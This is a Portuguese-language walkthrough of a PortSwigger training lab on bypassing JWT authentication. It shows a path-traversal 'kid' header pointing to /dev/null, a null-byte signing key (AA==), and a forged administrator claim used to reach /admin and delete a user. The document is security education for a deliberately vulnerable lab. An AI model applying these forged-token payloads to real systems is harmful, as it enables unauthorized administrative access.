# Lab 06 — JWT Authentication Bypass via KID Header Path Traversal

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal
**Categoria:** JWT

## Objetivo
Usar path traversal no parâmetro `kid` para apontar para `/dev/null` e assinar o JWT com uma chave nula (null byte), contornando a autenticação para deletar Carlos.

## Vulnerabilidade
O parâmetro `kid` é usado para localizar a chave de verificação no filesystem sem sanitização do path. Um atacante pode usar `../` para navegar até arquivos arbitrários do sistema. O arquivo `/dev/null` retorna conteúdo vazio, que equivale a assinar com uma string vazia — e como o atacante controla isso, pode criar um JWT assinado com essa "chave vazia" e o servidor verificará com sucesso.

## Credenciais
- Conta própria: `wiener:peter`

## Passos para resolver
1. Instalar JWT Editor Extension e fazer login com `wiener:peter`
2. Capturar o JWT do cookie de sessão e enviar ao Repeater
3. Na aba "JWT Editor Keys": gerar nova chave simétrica (Symmetric Key)
4. Editar a chave gerada e substituir o valor `k` por `AA==` (null byte em Base64URL)
5. Modificar o header JWT:
   ```json
   {
     "kid": "../../../../../../../dev/null",
     "alg": "HS256"
   }
   ```
6. Modificar o payload:
   ```json
   {"sub": "administrator"}
   ```
7. Assinar com a chave simétrica de null byte criada no passo 4
8. Acessar `/admin` e deletar Carlos via `/admin/delete?username=carlos`

## Payload / Exploit
```json
// Header JWT com path traversal
{
  "kid": "../../../../../../../dev/null",
  "alg": "HS256"
}

// Payload
{
  "sub": "administrator"
}
```

```
// Chave simétrica usada para assinar (valor k substituído)
k: AA==
// AA== é a representação Base64 de um byte nulo (0x00)
// ou string vazia em Base64
```

## Por que funciona
Quando o servidor lê o conteúdo de `/dev/null`, obtém uma string/bytes vazia — pois `/dev/null` é um dispositivo especial que retorna EOF imediatamente. O servidor usa esse conteúdo vazio como chave HMAC para verificar a assinatura. O atacante assina o JWT com `AA==` (equivalente a null byte / chave vazia) usando a chave simétrica criada no JWT Editor. A verificação HMAC com chave vazia no lado do servidor corresponde exatamente à assinatura feita pelo atacante, tornando o token válido.
